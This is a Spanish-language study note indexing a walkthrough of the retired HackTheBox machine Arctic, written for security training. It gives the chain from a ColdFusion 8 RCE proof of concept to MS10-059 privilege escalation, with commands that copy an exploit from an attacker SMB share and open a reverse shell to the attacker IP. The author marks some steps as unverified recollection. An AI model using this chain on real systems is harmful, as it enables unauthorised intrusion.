---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Arctic"
formato: máquina
leido: 
aliases:
  - HTB Arctic
  - Arctic
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-arctic

## De qué va

Máquina **Arctic** de HackTheBox (Windows, dificultad Fácil, retirada). Box viejo de app vulnerable: **Adobe ColdFusion 8** con RCE conocido da el foothold, y el privesc es un **exploit de kernel** sobre un Windows Server 2008 sin parches (MS10-059).

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta. Datos de un box retirado = públicos, no caducan. Objetivo = `10.10.10.X`; atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` → puerto **8500** lento = **ColdFusion 8** (`/CFIDE/administrator/`) → PoC de RCE (sube `.jsp` con msfvenom, lo ejecuta) → shell `tolis` → `systeminfo`: 2008 R2 **sin hotfix** → exploit-suggester → **MS10-059 (Chimichurri)** → SYSTEM.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Reconocimiento web]]
>
> 1. `nmap -p- -sS` + `-sCV` → **135**, **8500** (`fmtp?`), **49154**. El 8500 responde pero **tarda 20-30 s** por request (dato útil para los timeouts del exploit).
> 2. `http://10.10.10.X:8500` → listado de directorios; `/CFIDE/administrator/` es el panel de **Adobe ColdFusion 8**.

^recon

## Foothold — ColdFusion 8 RCE

> [!warning] Pasos de memoria — verificar contra el box (exploit app-específico, sensible a versión)
> **Técnica:** [[MOC - Reconocimiento web]] + explotación de app conocida (candidato a zettel: ColdFusion 8 RCE)
>
> 1. ColdFusion 8 tiene RCE conocido (directory traversal al hash del admin, o subida directa de `.jsp`). Uso un PoC que **genera un `.jsp` con `msfvenom`, lo sube y lo ejecuta**.
> 2. Configuro el PoC (`lhost`/`lport`/`rhost`), listener `nc -lvnp 443`, corro `python3 poc.py`.
> 3. **Confirma:** shell como `arctic\tolis`; `user.txt`.

^coldfusion

## Privesc — kernel MS10-059

> [!warning] Pasos de memoria — exploit de kernel, atado a build sin parches
> **Técnica:** explotación de kernel Windows (candidato: *Enumeración de privesc Windows* + MS10-059)
>
> 1. `systeminfo` → **Windows Server 2008 R2, build 7600, 0 hotfix** → candidato ideal a kernel exploit.
> 2. `windows-exploit-suggester --systeminfo sysinfo.txt` → entre los candidatos, **MS10-059** (Chimichurri).
> 3. Transfiero `Chimichurri.exe` por SMB (`impacket-smbserver share .`, `copy \\10.10.14.x\share\Chimichurri.exe`), listener `nc -nlvp 443`, y `Chimichurri.exe 10.10.14.x 443`.
> 4. **Confirma:** reverse shell como `nt authority\system`; `root.txt`.

^kernel

## Qué me llevo

- [ ] Técnicas que alimenta este box → explotación de app vieja + kernel exploit Windows (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-arctic`)
- [ ] Candidato a zettel: **ColdFusion 8 RCE** (traversal al hash del admin / upload `.jsp`) como ejemplo de explotación de app conocida.
- [ ] Candidato a matriz: **Enumeración de privesc Windows** (hueco conocido) — `systeminfo` + exploit-suggester + kernel exploit como rama "sin parches".

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). Arctic es un box de época: **app EOL con RCE público** + **kernel sin parchar**. Poco transferible a entornos modernos (de ahí los `[!warning]`), pero útil como caso de la rama "versión vieja sin hotfix" del privesc Windows. Datos del box son de un retirado público: no es dato de cliente.
